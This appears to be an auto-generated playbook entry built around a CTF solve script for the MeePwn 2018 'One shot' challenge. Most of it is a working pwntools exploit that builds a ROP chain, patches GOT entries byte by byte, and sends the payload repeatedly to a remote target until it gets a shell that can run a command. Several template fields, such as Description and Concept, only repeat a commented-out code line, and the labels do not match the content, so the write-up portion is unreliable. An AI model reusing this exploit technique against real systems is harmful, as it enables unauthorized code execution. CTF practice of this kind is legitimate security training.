# One shot

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4BE15ECCC58B829`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/meepwn-ctf-2018-quals/One shot/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/meepwn-ctf-2018-quals/One%20shot/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2018
**Difficulty:** 

## Description

#r = process("./one2", env={"LD_PRELOAD":"./libc-2.24.so"})

## Concept

#r = process("./one2", env={"LD_PRELOAD":"./libc-2.24.so"})

## Objective

Use the documented One shot script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- One shot
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

#r = process("./one2", env={"LD_PRELOAD":"./libc-2.24.so"})

**Expected:** The script's inputs and assumptions match the target.

### exploitation: One shot

Run the documented One shot script with challenge-specific values.

```python
from pwn import *

def adj(dicc):
    if dicc < 0:
        return 0x10000000000000000 + dicc
    return dicc

while True:
    r = remote("{target_ip}", 31338 )
    #r = process("./one2", env={"LD_PRELOAD":"./libc-2.24.so"})
    poprbp = 0x00000000004005c0
    bss = 0x000601100
    readplt = 0x0000000000400540
    readgot = 0x601030
    poprdi = 0x0000000000400843
    poprsi = 0x0000000000400841
    poprsp = 0x000000000040083d # pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret
    bigdiccgadget = 0x4006D8
    clgadget = 0x00000000004006f6# add byte ptr [rbx + 0x5d5bf445], cl; ret;
    poprbx = 0x00000000004006fa # pop rbx ; pop rbp ; ret
    closegot = 0x601028
    exitgot = 0x601038
    alarmgot = 0x601020

    cmd = "cat flag | whatever"
    payload = p32(0x8a919ff0) + "\xf6AAA\x37BBB\x40CCC" + cmd + "B"*(132-12-len(cmd))

    payload += p64(0x400660)
    payload += p64(poprbx)
    payload += p64(adj(closegot+2 - 0x5d5bf445))
    payload += p64(0x0)
    payload += p64(clgadget)
    payload += p64(0x400660)
    payload += p64(poprbx)
    payload += p64(adj(closegot+1 - 0x5d5bf445))
    payload += p64(0x0)
    payload += p64(clgadget)
    payload += p64(0x400660)
    payload += p64(poprbx)
    payload += p64(adj(closegot - 0x5d5bf445))
    payload += p64(bss)
    payload += p64(clgadget)
    payload += p64(0x400530)

    print payload
    print hex(len(payload))

    r.sendline(payload)
    try:
        dicc = r.recvuntil("Segmentation", timeout=5)
        if "Segmentation" not in dicc:
            r.interactive()
    except:
        pass

    r.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/meepwn-ctf-2018-quals/One shot/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/meepwn-ctf-2018-quals/One%20shot/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
